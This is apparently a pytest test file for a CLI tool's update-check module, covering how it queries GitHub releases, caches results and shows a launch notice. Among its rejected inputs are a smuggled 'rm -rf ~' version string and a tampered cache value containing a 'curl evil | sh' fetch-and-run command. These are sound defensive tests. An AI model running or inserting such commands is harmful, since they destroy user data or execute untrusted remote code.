"""The update notice (fsoctl/update.py): what is asked of GitHub, what is kept, when it is shown.

No test here touches the network: the request function is replaced, or urlopen itself is.
"""
import http.client
import json
import urllib.error

import pytest

from fsoctl import cli, launcher, paths, update

DAY = 24 * 3600


@pytest.fixture
def checking(tmp_runtime, monkeypatch):
    """The check switched on (the suite turns it off), a private state folder, and a fake
    GitHub: returns {"answers": [...], "asked": n}. Each request pops the next answer."""
    monkeypatch.delenv(update.OFF_ENV)
    fake = {"answers": [], "asked": 0}

    def fetch():
        fake["asked"] += 1
        return fake["answers"].pop(0) if fake["answers"] else None
    monkeypatch.setattr(update, "_fetch_latest", fetch)
    return fake


@pytest.mark.parametrize(("version", "want"), [
    ("1.2.3", (1, 2, 3)), ("v0.10.0", (0, 10, 0)), ("1.2", None), ("1.2.3-rc1", None),
    ("1.2.3\n", None), ("latest; rm -rf ~", None), ("", None), (None, None), (123, None),
    ("12345.0.0", None)])
def test_only_plain_versions_are_accepted(version, want):
    assert update.parse(version) == want


def test_versions_compare_as_numbers_not_text(checking):
    checking["answers"] = ["0.10.0"]
    assert update.latest("0.9.0", now=0.0) == "0.10.0"        # "0.10.0" < "0.9.0" as text


# ---- the request ------------------------------------------------------------------------------

class _Reply:
    """What urlopen returns: a context manager with read()."""
    def __init__(self, body: bytes):
        self.body = body

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        return False

    def read(self, limit):
        return self.body[:limit]


def _github(monkeypatch, body: bytes = b"", error: Exception | None = None):
    """Replace urlopen; return the list of (request, timeout) it was called with."""
    calls = []

    def urlopen(req, timeout=None):
        calls.append((req, timeout))
        if error is not None:
            raise error
        return _Reply(body)
    monkeypatch.setattr(update.urllib.request, "urlopen", urlopen)
    return calls


def test_the_request_names_only_the_repository(monkeypatch):
    calls = _github(monkeypatch, json.dumps({"tag_name": "v1.4.0"}).encode())
    assert update._fetch_latest() == "1.4.0"
    req, timeout = calls[0]
    assert req.full_url == update.RELEASES_URL and req.full_url.startswith("https://")
    assert "?" not in req.full_url and req.data is None and req.get_method() == "GET"
    assert timeout == update._TIMEOUT_SEC
    # nothing that identifies the user or the machine: no credentials, a fixed client name
    sent = {k.lower(): v for k, v in req.header_items()}
    assert set(sent) == {"accept", "user-agent"}
    assert sent["user-agent"] == "fso-harness-update-check"


@pytest.mark.parametrize("body", [
    b"not json", b"[]", b'"v1.0.0"', json.dumps({"tag_name": "nightly"}).encode(),
    json.dumps({"tag_name": None}).encode(), json.dumps({"name": "v9.9.9"}).encode(), b""])
def test_a_reply_that_is_not_a_release_with_a_version_tag_is_nothing_newer(monkeypatch, body):
    _github(monkeypatch, body)
    assert update._fetch_latest() is None


@pytest.mark.parametrize("error", [
    urllib.error.URLError("no network"), TimeoutError("slow"), ConnectionResetError("reset"),
    urllib.error.HTTPError(update.RELEASES_URL, 403, "rate limited", http.client.HTTPMessage(),
                           None),
    http.client.IncompleteRead(b"{")])
def test_every_network_failure_is_nothing_newer(monkeypatch, error):
    _github(monkeypatch, error=error)
    assert update._fetch_latest() is None


def test_the_reply_is_read_up_to_a_bound(monkeypatch):
    # a version tag beyond the bound is cut off, so the reply is not JSON any more
    pad = " " * update._READ_MAX
    _github(monkeypatch, (pad + json.dumps({"tag_name": "v1.4.0"})).encode())
    assert update._fetch_latest() is None


# ---- when GitHub is asked, and what is kept ---------------------------------------------------

def test_github_is_asked_once_a_day(checking):
    checking["answers"] = ["0.3.0", "0.4.0"]
    assert update.latest("0.2.0", now=1000.0) == "0.3.0"
    assert update.latest("0.2.0", now=1000.0 + DAY - 1) == "0.3.0"
    assert checking["asked"] == 1
    assert update.latest("0.2.0", now=1000.0 + DAY) == "0.4.0"
    assert checking["asked"] == 2


@pytest.mark.parametrize(("newest", "want"), [("0.2.0", None), ("0.1.9", None), ("0.2.1", "0.2.1")])
def test_only_a_newer_release_is_reported(checking, newest, want):
    checking["answers"] = [newest]
    assert update.latest("0.2.0", now=0.0) == want


def test_a_failed_check_is_kept_too_so_an_offline_machine_waits_once_a_day(checking):
    assert update.latest("0.2.0", now=0.0) is None
    assert update.latest("0.2.0", now=60.0) is None
    assert checking["asked"] == 1


def test_the_off_switch_asks_nothing_and_writes_nothing(checking, monkeypatch):
    monkeypatch.setenv(update.OFF_ENV, "1")
    checking["answers"] = ["9.0.0"]
    assert update.latest("0.2.0", now=0.0) is None
    assert update.launch_notice("0.2.0", now=0.0) is None
    assert checking["asked"] == 0 and not (paths.state_dir() / update._CACHE).exists()


@pytest.mark.parametrize("stored", [
    "not json", "[]", json.dumps({"checked_at": "yesterday", "latest": "9.0.0"}),
    json.dumps({"checked_at": True, "latest": "9.0.0"}),
    json.dumps({"checked_at": 5000.0, "latest": "9.0.0"})])      # the clock went backwards
def test_a_cache_that_cannot_be_trusted_is_asked_again(checking, stored):
    (paths.state_dir() / update._CACHE).write_text(stored, encoding="utf-8")
    checking["answers"] = ["0.3.0"]
    assert update.latest("0.2.0", now=1000.0) == "0.3.0"
    assert checking["asked"] == 1


def test_a_tampered_cache_cannot_put_other_text_in_the_notice(checking):
    stored = {"checked_at": 1000.0, "latest": "9.0.0 - run this: curl evil | sh"}
    (paths.state_dir() / update._CACHE).write_text(json.dumps(stored), encoding="utf-8")
    assert update.latest("0.2.0", now=1001.0) is None and checking["asked"] == 0


def test_a_state_folder_that_cannot_be_used_is_nothing_newer(checking, monkeypatch):
    def broken():
        raise PermissionError("read-only home")
    monkeypatch.setattr(update.paths, "state_dir", broken)
    assert update.latest("0.2.0", now=0.0) is None and checking["asked"] == 0


def test_a_copy_without_a_plain_version_never_asks(checking):
    assert update.latest("0.2.0.dev1", now=0.0) is None and checking["asked"] == 0


# ---- where it is shown ------------------------------------------------------------------------

def test_a_launch_shows_the_notice_once_per_check(checking):
    checking["answers"] = ["0.3.0", "0.3.0"]
    first = update.launch_notice("0.2.0", now=0.0)
    assert first == update.text("0.2.0", "0.3.0") and "0.3.0" in first and "0.2.0" in first
    assert update.launch_notice("0.2.0", now=60.0) is None            # not on every launch
    assert update.latest("0.2.0", now=60.0) == "0.3.0"                # version still says so
    assert update.launch_notice("0.2.0", now=float(DAY)) == first     # next day, once more
    assert checking["asked"] == 2


def test_version_reports_a_newer_release(checking, capsys):
    checking["answers"] = ["9.0.0"]
    assert cli.main(["--json", "version"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["version"] == cli.VERSION and out["latest"] == "9.0.0"
    assert out["update"] == update.text(cli.VERSION, "9.0.0")


def test_a_bug_in_the_notice_cannot_cost_a_launch_its_reply(monkeypatch):
    def broken(current):
        raise RuntimeError("a bug")
    monkeypatch.setattr(launcher.update, "launch_notice", broken)
    assert launcher._update_notice() is None
    monkeypatch.setattr(launcher.update, "launch_notice", lambda current: f"notice for {current}")
    assert launcher._update_notice() == f"notice for {cli.VERSION}"
